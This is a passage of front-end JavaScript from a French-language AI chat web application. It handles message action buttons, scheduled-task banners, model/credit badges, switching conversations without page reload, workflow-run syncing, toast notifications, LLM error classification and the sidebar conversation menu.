    return `
        <button class="msg-action-btn btn-copy" title="${copyTitle}">
            <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>Copier
        </button>
        <button class="msg-action-btn btn-regen" title="Regénérer la réponse">
            <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="1 4 1 10 7 10"/><path d="M3.51 15a9 9 0 1 0 .49-4.5"/></svg>Regénérer
        </button>
        ${trailingBtn}
        ${scheduleBtn}`;
}

/**
 * Horloge des tâches programmées : le tracé vient du serveur
 * (ScheduledTask::ICON_PATHS, window.SCHEDULE_ICON) — une seule icône pour la
 * routine, partout.
 */
function scheduleIconSvg(size, cls = '') {
    return `<svg${cls ? ` class="${cls}"` : ''} width="${size}" height="${size}" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">${window.SCHEDULE_ICON || ''}</svg>`;
}

/**
 * Sources cochées dans le menu « + » (Recherche Internet, connecteurs) :
 * reprises par le formulaire d'une tâche programmée créée depuis une réponse.
 * Clés = celles de ConnectorRegistry, comme Scheduler::ACCESS_FLAGS.
 */
const SCHEDULE_SOURCE_TOGGLES = {
    web: 'webAccessToggle', drive: 'driveAccessToggle', gmail: 'gmailAccessToggle',
    calendar: 'calendarAccessToggle', tasks: 'tasksAccessToggle', outlook: 'outlookAccessToggle',
    mscalendar: 'mscalendarAccessToggle', mstodo: 'mstodoAccessToggle', teams: 'teamsAccessToggle',
    sharepoint: 'sharepointAccessToggle',
    slack: 'slackAccessToggle',
};

function checkedScheduleSources() {
    return Object.entries(SCHEDULE_SOURCE_TOGGLES)
        .filter(([, id]) => document.getElementById(id)?.checked)
        .map(([key]) => key);
}

function scheduleUrlForMessage(messageId) {
    const params = new URLSearchParams({ from: String(messageId) });
    params.set('src', checkedScheduleSources().join(','));
    return '/settings/schedules/new?' + params.toString();
}

/**
 * Horloge de l'assistant (rangée d'identité de la zone de saisie) : le
 * formulaire d'une tâche avec CET assistant, les sources cochées et — s'il y
 * en a — le texte en cours de saisie. Le texte ne passe jamais par l'adresse
 * (journaux, historique) : il attend dans le stockage de session de l'onglet,
 * que schedules.js reprend une fois.
 */
const SCHEDULE_DRAFT_KEY = 'mia.scheduleDraft';
function openScheduleFromComposer(profileId) {
    const text = (msgInput?.value || '').trim();
    try {
        if (text) sessionStorage.setItem(SCHEDULE_DRAFT_KEY, JSON.stringify({ text, at: Date.now() }));
        else sessionStorage.removeItem(SCHEDULE_DRAFT_KEY);
    } catch (_e) {
        // Stockage indisponible (navigation privée) : le formulaire s'ouvre sans le texte.
    }
    const params = new URLSearchParams({ compose: '1' });
    if (profileId) params.set('profile', String(profileId));
    params.set('src', checkedScheduleSources().join(','));
    // Bases cochées dans le sélecteur du composer (hors celles de
    // l'assistant, verrouillées) : la tâche les reprend — validées par le serveur.
    const kbIds = Array.from(document.querySelectorAll('#kbPickerList .kb-picker-row[data-locked="0"]'))
        .filter((row) => row.querySelector('input[type="checkbox"]')?.checked)
        .map((row) => row.dataset.kbId)
        .filter(Boolean);
    if (kbIds.length) params.set('kb', kbIds.join(','));
    window.location.href = '/settings/schedules/new?' + params.toString();
}
document.getElementById('assistantScheduleBtn')?.addEventListener('click', (e) => {
    e.preventDefault();
    const btn = e.currentTarget;
    openScheduleFromComposer(btn.dataset.profileId || document.getElementById('profileSelect')?.value || '');
});

/** Bandeau en tête d'une conversation née d'une tâche — même balisage que templates/chat/index.php. */
function buildScheduledBannerHtml(banner) {
    if (!banner || !banner.name) return '';
    const sentence = banner.sentence ? `<span class="sched-banner-sentence">${escHtml(banner.sentence)}</span>` : '';
    const paused = banner.active ? '' : `<span class="sched-banner-paused">${escHtml(t('En pause'))}</span>`;
    return `<div class="sched-banner" id="scheduledBanner">
            ${scheduleIconSvg(16, 'sched-banner-icon')}
            <span class="sched-banner-text">
                <span class="sched-banner-kicker">${escHtml(t('Tâche programmée'))}</span>
                <strong>${escHtml(banner.name)}</strong>
                ${sentence}${paused}
            </span>
            <a class="sched-banner-link" href="${escAttr(banner.url || '/settings/schedules')}">${escHtml(t('Gérer la tâche'))}</a>
        </div>`;
}

// Bouton « Copier » d'un message utilisateur (révélé au clic sur le texte).
function buildUserActionsHtml() {
    return `
        <button class="msg-action-btn btn-copy-user" title="Copier le message">
            <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>Copier
        </button>`;
}

/** Refresh `.msg-actions` after streaming completes (text → maybe Save instead of PDF). */
function refreshAssistantActions(messageEl) {
    if (!messageEl) return;
    const actions = messageEl.querySelector('.msg-actions');
    const content = messageEl.querySelector('.msg-content');
    if (!actions || !content) return;
    const rawText = content.dataset?.raw || '';
    actions.innerHTML = buildAssistantActionsHtml(rawText);
    actions.dataset.imageOnly = isImageOnlyText(rawText) ? '1' : '0';
}

/**
 * Injecte le badge LLM (provider + modèle [+ crédits]) sous la bulle assistant.
 * `messageEl` = élément `.message` racine. Idempotent : remplace badge existant.
 * `badge` = payload renvoyé par le backend dans l'événement SSE `done`.
 * `credits` = nombre de crédits consommés par cette réponse (>0 pour afficher).
 */
function applyLlmBadge(messageEl, badge, credits = 0, responseMs = null) {
    if (!messageEl || !badge || !badge.provider) return;
    const body = messageEl.querySelector('.msg-body');
    if (!body) return;
    const existing = body.querySelector('.msg-llm-badge');
    if (existing) existing.remove();

    const provLabel = String(badge.provider_label || badge.provider || '');
    const modelLabel = String(badge.model_label || badge.model || '');
    const tooltip = provLabel + (modelLabel ? ' · ' + modelLabel : '');
    const text = modelLabel || provLabel;

    const el = document.createElement('div');
    el.className = 'msg-llm-badge';
    el.title = tooltip;
    if (badge.provider_logo) {
        const img = document.createElement('img');
        img.src = badge.provider_logo;
        img.alt = provLabel;
        img.className = 'msg-llm-badge-logo';
        img.width = 16;
        img.height = 16;
        img.style.cssText = 'width:16px;height:16px;flex:0 0 16px;border-radius:50%;object-fit:contain';
        el.appendChild(img);
    }
    const span = document.createElement('span');
    span.className = 'msg-llm-badge-text';
    span.textContent = text;
    el.appendChild(span);

    const creditsN = Math.max(0, Number(credits) || 0);
    const creditsSpan = document.createElement('span');
    creditsSpan.className = 'msg-llm-badge-credits';
    creditsSpan.title = t('Crédits consommés par cette réponse');
    creditsSpan.innerHTML = '· ' + creditsN.toLocaleString('fr-FR') + t(' crédits');
    if (creditsN <= 0) creditsSpan.hidden = true;
    el.appendChild(creditsSpan);

    const msN = Math.max(0, Number(responseMs) || 0);
    const timeSpan = document.createElement('span');
    timeSpan.className = 'msg-llm-badge-time';
    timeSpan.title = t('Temps de génération de la réponse');
    timeSpan.innerHTML = '· ' + (msN / 1000).toLocaleString('fr-FR', { minimumFractionDigits: 1, maximumFractionDigits: 1 }) + ' s';
    if (msN <= 0) timeSpan.hidden = true;
    el.appendChild(timeSpan);

    // Insérer avant les boutons d'action si présents, sinon en fin de body
    const actions = body.querySelector('.msg-actions');
    if (actions) body.insertBefore(el, actions);
    else body.appendChild(el);
}

/** Met à jour uniquement la partie crédits du badge d'un message (sans toucher au reste). */
function updateLlmBadgeCredits(messageEl, credits) {
    if (!messageEl) return;
    const span = messageEl.querySelector('.msg-llm-badge .msg-llm-badge-credits');
    if (!span) return;
    const creditsN = Math.max(0, Number(credits) || 0);
    span.innerHTML = '· ' + creditsN.toLocaleString('fr-FR') + t(' crédits');
    span.hidden = creditsN <= 0;
}

// =========================================================
// NAVIGATION SPA ENTRE CONVERSATIONS
// =========================================================

/**
 * Change de conversation sans recharger la page.
 * Le stream en cours continue en arrière-plan.
 */
/**
 * Dit aux voisins (volet d'avancement d'un workflow) quelle conversation est
 * affichée, et l'exécution de workflow dont elle est le fil (0 sinon).
 */
function announceConversation(convId, workflowRunId) {
    const main = document.querySelector('.chat-main');
    if (main) main.dataset.workflowRun = String(Number(workflowRunId) || 0);
    try {
        window.dispatchEvent(new CustomEvent('mia:conversation-shown', { detail: { id: String(convId || ''), workflowRunId: Number(workflowRunId) || 0 } }));
    } catch (_e) { /* best-effort */ }
}

/**
 * Cartes affichées qui n'attendent plus rien côté serveur — la validation d'un
 * workflow arrêté depuis son volet, tranchée depuis la page de l'exécution,
 * expirée : elles gardaient leurs boutons jusqu'au rechargement, où elles
 * disparaissaient (recette du 2026-11-09). Une carte en cours de décision ici
 * (un bouton désactivé : la réponse est en route) est laissée à sa réponse.
 */
function closeStaleDriveCards(wrap, pendingIds) {
    wrap.querySelectorAll('.drive-confirm-card[data-action-id]').forEach((card) => {
        if (pendingIds.has(String(card.dataset.actionId))) return;
        if (['is-done', 'is-cancelled', 'is-failed', 'is-superseded', 'is-closed'].some((c) => card.classList.contains(c))) return;
        if (card.querySelector('button:disabled')) return;
        card.classList.add('is-superseded', 'is-closed');
        card.querySelector('.drive-confirm-actions')?.remove();
        card.querySelector('.wf-card-extra')?.remove();
        card.querySelector('.voice-cmd-hint')?.remove();
        card.querySelector('.mail-draft-panel')?.remove();
        card.querySelectorAll('input, textarea, select').forEach((el) => { el.disabled = true; });
        card.querySelectorAll('[contenteditable="true"]').forEach((el) => { el.setAttribute('contenteditable', 'false'); });
        const statusEl = card.querySelector('.drive-confirm-status');
        if (statusEl) {
            statusEl.hidden = false;
            statusEl.textContent = t('Cette carte n’attend plus de décision.');
        }
    });
}

let tailSyncRetry = null;
function deferTailSync() {
    if (tailSyncRetry) return;
    tailSyncRetry = setTimeout(() => { tailSyncRetry = null; syncConversationTail(); }, 1500);
}

/**
 * Remet la conversation affichée à jour SANS la redessiner : les messages
 * écrits depuis par le moteur d'un workflow (résultat d'une condition, carte
 * de validation, livrable) s'ajoutent à la fin, les cartes encore en attente
 * apparaissent, et la réponse d'une nouvelle étape en train de s'écrire se
 * rattache comme un flux ordinaire. Appelé par le volet d'avancement quand
 * l'exécution a bougé. Rien pendant qu'une réponse s'écrit dans ce fil : elle
 * se termine d'abord, puis la synchro est REJOUÉE (deferTailSync). Le volet ne
 * la redemande qu'au changement de son état : le moteur pose la condition et
 * la carte suivantes pendant que la réponse de l'étape finit de s'écrire ici,
 * et sans ce rejeu elles n'apparaissaient qu'au rechargement (recette du
 * 2026-11-09, carte rouverte après un renvoi).
 */
async function syncConversationTail() {
    const cid = String(visibleConvId || '');
    if (!cid) return;
    const live = activeStreams.get(cid);
    if (live && !live.done) { deferTailSync(); return; }
    try {
        const res = await fetchWithSessionGuard(`/chat/${cid}/json`, { headers: { 'X-CSRF-Token': csrfToken } });
        if (!res.ok) return;
        const data = await res.json();
        if (!data.ok || String(visibleConvId) !== cid) return;
        const wrap = document.getElementById('chatMessages');
        if (!wrap) return;
        const known = new Set(Array.from(wrap.querySelectorAll('.message[data-message-id]')).map((el) => String(el.dataset.messageId)));
        let added = 0;
        for (const msg of (data.messages || [])) {
            if (known.has(String(msg.id))) continue;
            const files = (msg.files || []).map((f) => ({ name: f.name, type: f.type, previewUrl: null }));
            appendMessage(msg.role, msg.content, files, false, { messageId: msg.id, llmBadge: msg.llm_badge || null, creditsUsed: Number(msg.credits_used ?? 0), responseMs: Number(msg.response_ms ?? 0), actions: msg.actions || null, plan: msg.plan || null, suite: msg.suite || null, offer: msg.offer || null, suggestion: typeof msg.suggestion === 'string' ? msg.suggestion : null, runHtml: msg.run_html || '', tablesHtml: msg.tables_html || '', web: msg.web || null });
            added++;
        }
        const shown = new Set(Array.from(wrap.querySelectorAll('.drive-confirm-card[data-action-id]')).map((el) => String(el.dataset.actionId)));
        const pendingList = Array.isArray(data.pending_actions) ? data.pending_actions : [];
        const fresh = pendingList.filter((p) => !shown.has(String(p.id)));
        if (fresh.length) renderPendingDriveActions(fresh);
        closeStaleDriveCards(wrap, new Set(pendingList.map((p) => String(p.id))));
        // Une étape vient de démarrer : sa réponse s'écrit, on s'y rattache.
        const jr = await fetchWithSessionGuard('/jobs/active', { headers: { 'X-CSRF-Token': csrfToken } });
        if (jr.ok && String(visibleConvId) === cid) {
            const jd = await jr.json();
            (jd.jobs || []).forEach((job) => {
                if (job.type !== 'chat' || String(job.conversation_id) !== cid) return;
                const st = activeStreams.get(cid);
                if (st && !st.done) return;
                const el = appendMessage('assistant', '', [], true);
                updateStreamPhase(el, 'analyzing');
                attachChatJob(job.id, job.conversation_id, el);
                added++;
            });
        }
        if (added || fresh.length) {
            syncContinueButton();
            scrollBottom(false);
        }
    } catch (_e) {
        // Best-effort : le prochain sondage réessaiera.
    }
}
window.miaSyncConversation = syncConversationTail;

async function switchConversation(targetId) {
    if (!await ensureSessionActive()) return;

    const targetStr = String(targetId);
    if (targetStr === String(visibleConvId)) return;

    visibleConvId = targetStr;
    closeHtmlViewer();
    closeVideoViewer();
    closeDeckViewer();
    closeTablesViewer();
    // Une conversation vocale est attachée au fil qu'elle écoute : en changer
    // la termine (la réponse en cours, elle, continue côté serveur).
    window.stopVoiceChat?.();
    history.pushState({ convId: targetStr }, '', `/chat/${targetStr}`);

    // Mise à jour de la sidebar
    document.querySelectorAll('.conv-item').forEach(a => {
        a.classList.toggle('active', String(a.dataset.id) === targetStr);
    });
    // Nouveau résultat d'une tâche programmée : lu en l'ouvrant (le serveur
    // l'enregistre dans /chat/{id}/json).
    document.querySelectorAll(`.conv-item[data-id="${targetStr}"].is-unread`).forEach(a => {
        a.classList.remove('is-unread');
        a.querySelector('.conv-unread-dot')?.remove();
    });

    // Mise à jour du convId caché et du bouton
    document.getElementById('convId').value = targetStr;
    sendBtn.disabled = true;
    document.querySelector('.chat-main')?.classList.remove('is-home');
    window.MiaComposerHints?.setSuggestion?.(null);

    // Affichage d'un indicateur de chargement
    const chatMsgsEl = document.getElementById('chatMessages');
    chatMsgsEl.innerHTML = '<div style="display:flex;align-items:center;justify-content:center;height:200px;gap:10px;color:var(--text-muted)"><svg style="animation:spin 1s linear infinite" width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M21 12a9 9 0 1 1-6.219-8.56"/></svg>Chargement…</div>';

    try {
        const res = await fetchWithSessionGuard(`/chat/${targetStr}/json`, {
            headers: { 'X-CSRF-Token': csrfToken }
        });
        if (!res.ok) throw new Error(`HTTP ${res.status}`);
        const data = await res.json();
        if (!data.ok) throw new Error(t('Erreur serveur'));

        // Mise à jour de la valeur LLM (pour envoi de messages)
        const llmInput = document.getElementById('llmSelect');
        if (llmInput) llmInput.value = data.conversation.llm_used || '';
        const llmKey = llmInput?.value || '';
        const pickerBtn = document.getElementById('llmPickerBtn');
        const pickerItem = document.querySelector(`#llmPickerList .llm-picker-item[data-value="${llmKey.replace(/\\/g,'\\\\').replace(/"/g,'\\"')}"]`);
        if (pickerBtn && pickerItem) {
            const icon = pickerBtn.querySelector('img');
            const label = pickerBtn.querySelector('span');
            if (icon) icon.src = pickerItem.dataset.logo || '';
            if (label) label.textContent = pickerItem.dataset.label || llmKey;
            document.querySelectorAll('#llmPickerList .llm-picker-item').forEach(i => i.classList.remove('active'));
            pickerItem.classList.add('active');
        }
        updateLlmInfoBar(llmInput?.value || '');
        updateTopToolbarMeta({
            modelLabel: pickerItem?.dataset?.label || llmKey,
            modelCost: pickerItem?.dataset?.cost || 0,
            modelCostTitle: pickerItem?.dataset?.costTitle || '',
            modelLogo: pickerItem?.dataset?.logo || '',
            historyCount: Array.isArray(data.messages) ? data.messages.length : 0,
        });
        applyConversationCreditsTotal(data.conversation_credits_total || 0);

        // Mise à jour du titre de page
        document.title = data.conversation.title || t('Conversation');

        // Avatar d'assistant pour les messages : TOUJOURS celui de la
        // conversation visible ('' si aucun profil → logo par défaut).
        window.ACTIVE_PROFILE_AVATAR = data.profile?.avatar || '';

        // Identité de l'assistant : elle vit dans le composer (rangée haute de
        // la pilule), la toolbar est masquée en mode assistant par le CSS
        // (.has-assistant) — cf. CLAUDE.md « Identité de l'assistant dans le composer ».
        const toolbarSels   = document.getElementById('toolbarSelectors');
        const llmInlineWrap = document.getElementById('llmInlinePickerWrap');
        const llmPickerList = document.getElementById('llmPickerList');
        const profileSelEl  = document.getElementById('profileSelect');
        if (data.profile) {
            if (profileSelEl) profileSelEl.innerHTML =
                `<option value="${escAttr(String(data.profile.id))}" data-color="${escAttr(data.profile.color||'')}" data-avatar="${escAttr(data.profile.avatar||'')}" selected>${escHtml(data.profile.name||'Assistant')}</option>`;
            // Modèle affiché = default_llm COURANT de l'assistant (ce que send()
            // utilise réellement), pas le llm_used figé à la création.
            const identityLlmKey = (data.profile.default_llm && window.LLM_INFO?.[data.profile.default_llm])
                ? data.profile.default_llm : llmKey;
            renderAssistantIdentity(data.profile, {
                llmKey:    identityLlmKey,
                llmInfo:   window.LLM_INFO?.[identityLlmKey],
                tools:     Array.isArray(data.profile.tools) ? data.profile.tools : [],
                kbs:       Array.isArray(data.knowledge_bases?.profile) ? data.knowledge_bases.profile : [],
                canManage: !!data.profile_can_manage,
            });
            if (toolbarSels)   toolbarSels.style.display   = 'none';
            if (llmInlineWrap) llmInlineWrap.style.display = 'none';
            if (llmPickerList) llmPickerList.style.display = 'none';
        } else {
            if (profileSelEl) profileSelEl.innerHTML = '';
            renderAssistantIdentity(null);
            if (toolbarSels)   toolbarSels.style.display   = '';
            if (llmInlineWrap) llmInlineWrap.style.display = '';
        }
        applyProfileColor(data.profile?.color || '');

        // Rendu des messages
        chatMsgsEl.innerHTML = '';
        document.getElementById('chatToolbar')?.style.setProperty('display', '');
        // Conversation d'assistant encore vide : sa présentation occupe l'espace
        // (même rendu que le serveur ; appendMessage la retire au 1er message).
        if (data.profile && !(Array.isArray(data.messages) && data.messages.length)) {
            chatMsgsEl.innerHTML = buildAssistantWelcomeHtml(data.profile);
        }
        // Conversation née d'une tâche programmée : bandeau en tête du fil.
        if (data.scheduled_task) {
            chatMsgsEl.insertAdjacentHTML('afterbegin', buildScheduledBannerHtml(data.scheduled_task));
        }

        for (const msg of data.messages) {
            const files = (msg.files || []).map(f => ({
                name: f.name,
                type: f.type,
                previewUrl: null, // Pas de base64 dans la réponse JSON (performance)
            }));
            appendMessage(msg.role, msg.content, files, false, { messageId: msg.id, llmBadge: msg.llm_badge || null, creditsUsed: Number(msg.credits_used ?? 0), responseMs: Number(msg.response_ms ?? 0), actions: msg.actions || null, plan: msg.plan || null, suite: msg.suite || null, offer: msg.offer || null, suggestion: typeof msg.suggestion === 'string' ? msg.suggestion : null, runHtml: msg.run_html || '', tablesHtml: msg.tables_html || '', web: msg.web || null });
        }
        // Cartes d'approbation encore en attente dans cette conversation.
        renderPendingDriveActions(Array.isArray(data.pending_actions) ? data.pending_actions : []);
        syncContinueButton();

        // Si cette conv a un stream actif, on rattache un élément DOM
        const stream = activeStreams.get(targetStr);
        if (stream && !stream.done) {
            const newEl = appendMessage('assistant', stream.rawText, [], true);
            stream.el = newEl;
            // Actions déjà tracées pendant que la conv était masquée → pile
            // rétablie, avec le plan et la note d'avancement en cours.
            if (stream.plan) renderPlanCard(newEl.closest('.msg-body'), stream.plan, !stream.done);
            if ((Array.isArray(stream.actions) && stream.actions.length) || (Array.isArray(stream.running) && stream.running.length)) {
                renderActionTrace(newEl.closest('.msg-body'), stream.actions || [], stream.running || []);
            }
            if (stream.progress) renderProgressNote(newEl.closest('.msg-body'), stream.progress);
            // Erreur déjà reçue pendant que la conv était masquée → bloc d'erreur.
            if (stream.hadError && stream.errorPayload) {
                renderInlineError(newEl, stream.errorPayload);
            } else if (stream.rawText) {
                // Rétablir la phase courante (ou cacher le bandeau si des chunks sont déjà arrivés)
                newEl.querySelector('.stream-phase')?.remove();
                scheduleStreamingMarkdownRender(newEl, { instant: true });
            } else if (stream.currentPhase) {
                updateStreamPhase(newEl, stream.currentPhase);
            }
            sendBtn.disabled = true;
        } else {
            sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        }

        // Générations asynchrones encore en cours sur cette conversation : le
        // flux n'a jamais été coupé, seul l'affichage est à reconstruire.
        restoreJobPlaceholders(targetStr);
        refreshSendStopUi();

        // Outil engagé sur cette conversation → pastille rétablie.
        syncToolForConversation();

        // Bases de connaissances de la conversation affichée : sélection ET
        // lignes verrouillées de son assistant (elles changent avec lui). La
        // charge est déjà dans la réponse, aucune requête supplémentaire.
        window.syncKbForConversation?.(data.knowledge_bases);

        // Brouillon laissé sur CETTE conversation → restauré (champ vide seulement).
        restoreComposerDraft();

        // Question de MIA (mémoire) restée sans réponse sous la dernière réponse.
        window.MiaMemoryQuestion?.attach(data.memory_question || null);

        // Tables de travail : la puce de la zone de saisie est celle de CETTE conversation.
        window.MiaTables?.setChip(data.tables?.chip || null);

        // Conversation d'une exécution de workflow : le volet « Avancement »
        // la suit (workflow-progress.js — la discussion d'abord).
        announceConversation(targetStr, data.workflow_run_id || 0);

        scrollBottom(true);

    } catch (err) {
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
        chatMsgsEl.innerHTML = '<p style="padding:2rem;text-align:center;color:var(--text-muted)">Impossible de charger la conversation.</p>';
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
    }
}

/** Ajoute une conv créée via AJAX dans la sidebar (sans rechargement). */
function addConvToSidebar(id, title, llm) {
    const list = document.getElementById('convList');
    if (!list) return;
    // Retire le message "Aucune conversation" s'il est présent
    list.querySelector('.conv-empty')?.remove();
    // Désactive les items actifs existants
    list.querySelectorAll('.conv-item.active').forEach(a => a.classList.remove('active'));
    const a = document.createElement('a');
    a.href = `/chat/${id}`;
    a.className = 'conv-item active';
    a.dataset.id = String(id);
    a.dataset.pinned = '0';
    a.dataset.ts = String(Math.floor(Date.now() / 1000));
    // Marqueur devant le titre : même règle que les gabarits (chat/index.php,
    // chat-shell-sidebar.php) — couleur de l'assistant choisi, sinon l'anneau
    // neutre d'une conversation ordinaire. Couleur validée : elle part dans un style.
    const color = String(profileSel?.selectedOptions?.[0]?.dataset.color || '');
    let marker = '<span class="conv-plain-dot" aria-hidden="true"></span>';
    if (profileSel?.value && /^#[0-9a-fA-F]{6}$/.test(color)) {
        a.style.setProperty('--conv-color', color);
        marker = '<span class="conv-color-bar"></span>';
    }
    a.innerHTML = marker + `<span class="conv-title">${escHtml(title)}</span>`
                + `<button type="button" class="conv-menu-btn" data-conv-menu data-id="${id}" aria-label="Actions" aria-haspopup="true" aria-expanded="false">`
                +   '<svg width="16" height="16" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true"><circle cx="5" cy="12" r="1.7"/><circle cx="12" cy="12" r="1.7"/><circle cx="19" cy="12" r="1.7"/></svg>'
                + '</button>';
    list.prepend(a);
    regroupConvList(list);
}

/** Met à jour le titre d'une conversation dans la sidebar (et `<title>` si active). */
function applyConversationTitle(cid, title) {
    if (!cid || !title) return;
    document.querySelectorAll(`.conv-item[data-id="${cid}"] .conv-title`).forEach(el => {
        el.textContent = title;
    });
    if (String(cid) === String(convId())) {
        document.title = title;
    }
}

/**
 * Affiche un toast de notification. `opts.title` : une cause nommée en tête
 * (« Crédit épuisé chez OpenAI »), le message dessous — un tel toast reste
 * plus longtemps (on lit deux lignes, pas une) et ne part pas tant que le
 * pointeur est dessus.
 */
function showToast(message, type = 'info', opts = {}) {
    let container = document.getElementById('toastContainer');
    if (!container) {
        container = document.createElement('div');
        container.id = 'toastContainer';
        container.style.cssText = 'position:fixed;bottom:24px;right:24px;display:flex;flex-direction:column;gap:8px;z-index:9999';
        document.body.appendChild(container);
    }
    const toast = document.createElement('div');
    toast.className = `toast toast-${type}`;
    const title = opts && opts.title ? String(opts.title) : '';
    if (title) {
        toast.classList.add('toast-titled');
        toast.setAttribute('role', 'alert');
        const strong = document.createElement('strong');
        strong.className = 'toast-title';
        strong.textContent = title;
        const text = document.createElement('span');
        text.className = 'toast-text';
        text.textContent = message;
        toast.append(strong, text);
    } else {
        toast.textContent = message;
    }
    container.appendChild(toast);
    setTimeout(() => toast.classList.add('toast-visible'), 10);
    const duration = (opts && opts.duration) || (title ? 9000 : 4000);
    let timer = null;
    const leave = () => {
        toast.classList.remove('toast-visible');
        setTimeout(() => toast.remove(), 300);
    };
    const arm = () => { clearTimeout(timer); timer = setTimeout(leave, duration); };
    toast.addEventListener('mouseenter', () => clearTimeout(timer));
    toast.addEventListener('mouseleave', arm);
    arm();
}

/**
 * Panne d'une session vocale vue par le NAVIGATEUR seul (dictée : canal direct
 * avec OpenAI) — retrouvée par son code ou son statut, présentée avec les
 * mots du serveur (window.LLM_ERROR_OPENAI). Null : rien de reconnu.
 */
function openAiSessionError(code, status) {
    const table = window.LLM_ERROR_OPENAI || {};
    const c = String(code || '');
    let kind = null;
    if (/insufficient_quota|billing|quota/i.test(c) || status === 402) kind = 'quota';
    else if (/invalid_api_key|authentication|unauthorized|expired/i.test(c) || status === 401) kind = 'auth';
    else if (/permission|forbidden|unsupported_country/i.test(c) || status === 403) kind = 'permission';
    else if (/rate_limit/i.test(c) || status === 429) kind = 'rate_limit';
    else if (/overloaded|capacity/i.test(c)) kind = 'overloaded';
    else if (/server_error|internal/i.test(c) || status >= 500) kind = 'server';
    return kind && table[kind] ? table[kind] : null;
}

/**
 * Toast d'une panne présentée par le serveur (charge utile `llm_error` :
 * titre + message lisibles). `prefix` dit ce qui n'a pas pu se faire
 * (« Dictée impossible »). Repli sur le texte seul sans charge utile.
 */
function showLlmErrorToast(payload, fallbackMessage, prefix = '') {
    const p = payload && typeof payload === 'object' ? payload : null;
    if (!p || !p.message) {
        showToast(prefix ? prefix + ' : ' + fallbackMessage : fallbackMessage, 'error');
        return;
    }
    const title = String(p.title || '');
    const type = ['rate_limit', 'overloaded', 'server', 'network', 'timeout', 'empty', 'generic'].includes(p.kind) ? 'error' : 'warning';
    showToast(String(p.message), type, { title: prefix ? (title ? prefix + ' — ' + title : prefix) : (title || t('Une erreur est survenue')) });
}

// =========================================================
// MENU CONTEXTUEL CONVERSATION (Renommer / Épingler / Supprimer)
// =========================================================
const PIN_ICON_SVG = '<svg class="conv-pin-icon" width="11" height="13" viewBox="0 0 384 512" fill="currentColor" aria-hidden="true"><path d="M32 32C32 14.3 46.3 0 64 0L320 0c17.7 0 32 14.3 32 32s-14.3 32-32 32l-29.5 0 10.3 134.1c37.1 21.2 65.8 56.4 78.2 99.7l3.8 13.4c2.8 9.7 .8 20-5.2 28.1S362 352 352 352L32 352c-10 0-19.5-4.7-25.5-12.7s-8-18.4-5.2-28.1L5 297.8c12.4-43.3 41-78.5 78.2-99.7L93.5 64 64 64C46.3 64 32 49.7 32 32zM160 400l64 0 0 112c0 17.7-14.3 32-32 32s-32-14.3-32-32l0-112z"/></svg>';

const convMenu = document.getElementById('convMenu');
let convMenuTargetId = null;        // id de la conversation visée par le menu
let convMenuTargetEl  = null;       // référence à l'élément .conv-item correspondant

function closeConvMenu() {
    if (!convMenu || convMenu.hidden) return;
    convMenu.hidden = true;
    document.querySelectorAll('.conv-menu-btn[aria-expanded="true"]').forEach(b => b.setAttribute('aria-expanded', 'false'));
    convMenuTargetId = null;
    convMenuTargetEl = null;
}

function openConvMenu(btn) {
    if (!convMenu) return;
    const id   = btn.dataset.id;
    const item = btn.closest('.conv-item');
    if (!id || !item) return;

    convMenuTargetId = id;
    convMenuTargetEl = item;
    const isPinned   = item.dataset.pinned === '1';

    const pinLabel = convMenu.querySelector('[data-pin-label]');
    if (pinLabel) pinLabel.textContent = isPinned ? t('Désépingler') : t('Épingler');

    // Position : sous le bouton, alignée à droite, contrainte au viewport.
    convMenu.hidden = false;
    convMenu.style.visibility = 'hidden';
    // Pixels d'ÉCRAN jusqu'à l'écriture, divisés alors par la taille
    // d'affichage (zoom de <html>, cf. head-meta.php).
    const z       = window.miaUiZoom ? window.miaUiZoom() : 1;
    const btnRect = btn.getBoundingClientRect();
    const menuW   = convMenu.offsetWidth * z;
    const menuH   = convMenu.offsetHeight * z;
    let left = btnRect.right - menuW;
    let top  = btnRect.bottom + 4;
    // Plancher : la zone sûre (barre d'état / encoche) hors navigateur, sinon le
    // rabattement vers le haut place le menu sous l'horloge.
    const minTop = safeAreaTop() + 8;
    if (left < 8) left = 8;
    if (left + menuW > window.innerWidth - 8) left = window.innerWidth - menuW - 8;
    if (top + menuH > window.innerHeight - 8) top = btnRect.top - menuH - 4;
    convMenu.style.left = `${Math.max(8, left) / z}px`;
    convMenu.style.top  = `${Math.max(minTop, top) / z}px`;
    convMenu.style.visibility = '';

    btn.setAttribute('aria-expanded', 'true');
}

// Fermeture sur clic hors / Escape / scroll / resize.
document.addEventListener('click', (e) => {
    if (!convMenu || convMenu.hidden) return;
    if (e.target.closest('#convMenu')) return;
    if (e.target.closest('[data-conv-menu]')) return;
    closeConvMenu();
});
document.addEventListener('keydown', (e) => {
    if (e.key === 'Escape') closeConvMenu();
});
window.addEventListener('resize', closeConvMenu);
document.querySelector('.conv-list')?.addEventListener('scroll', closeConvMenu, true);

// MENU COMPTE : ouverture/fermeture/position déplacées dans user-menu.js
// (partagé chat + admin + paramètres). Chargé avant chat.js.

// ---- Renommer : édition inline du titre ----
function startRename(item, id) {
    closeConvMenu();
    const titleEl = item.querySelector('.conv-title');
    if (!titleEl) return;
    const currentTitle = titleEl.textContent || '';
    const input = document.createElement('input');
    input.type        = 'text';
    input.value       = currentTitle;
    input.maxLength   = 200;
    input.className   = 'conv-title-edit';
    input.spellcheck  = false;
    titleEl.replaceWith(input);
    item.classList.add('is-editing');
    input.focus();
    input.select();

    let done = false;
    const restore = (text) => {
        if (done) return;
        done = true;
